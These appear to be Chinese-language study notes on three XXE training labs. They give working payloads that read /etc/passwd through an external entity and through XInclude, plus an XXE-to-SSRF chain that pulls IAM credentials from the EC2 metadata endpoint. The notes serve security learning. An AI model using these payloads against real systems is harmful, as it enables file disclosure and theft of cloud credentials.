#XML external entity (XXE) injection【允许自定义实体，可以访问外部资源】
##关卡一：Exploiting XXE using external entities to retrieve files
**目标**：注入一个 XML 外部实体，读取 `/etc/passwd` 文件的内容。
**攻击payload**:<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
**原理**：1.抓包找到这样的XML格式
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
          2.将payload写进去：
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
        3.DOCTYPE:强制插入规则；ENTITY xxe：定义变量名字叫xxe；SYSTEM：变量值在system；地址为"file:///etc/passwd"
        4.<productId>&xxe;</productId>放到这里
        
##总结：在别人的地盘（服务器），强行撑开领域（注入DTD，<!DOCTYPE test []>），在领域里制定我的规则（定义<!ENTITY xxe SYSTEM "file:///etc/passwd"> ），
领域覆盖了它原本的地盘，接管了他的人民，规定必须遵循我的规则，洗脑听我的命令（ <productId>&xxe;</productId>）

##关卡二：Exploiting XXE to perform SSRF attacks
**目标**：从 EC2 元数据接口拿到服务器的 IAM 秘密访问密钥
**攻击payload**：<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>
**原理**：1.抓包
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "http://169.254.169.254/"> ]>【注入payload】http://169.254.169.254/靶场提供地址
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
2.查看返回,第一次返回字段latest，将其拼到地址后面，"http://169.254.169.254/latest"
3.再次发送，将字段一次次拼到地址后面，直到返回密钥，地址最后为http://169.254.169.254/latest/meta-data/iam/security-credentials/admin

##总结：一层层深入，直到拿到密钥，利用 XXE 漏洞发起 SSRF 攻击

##关卡三：Exploiting XInclude to retrieve files【利用XInclude】
**目标**：拿到/etc/passwd目录下内容
**攻击payload**：<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>
**原理**：1.'<foo></foo>'XML中自定义标签，用来包炸弹
          2.xmlns:xi="http://www.w3.org/2001/XInclude：给解析器看的，我要使用Xinclude
          3.<xi:include parse="text" href="file:///etc/passwd"/>：起爆器
            parse="text"按照文件处理
            href="file:///etc/passwd"目标地址
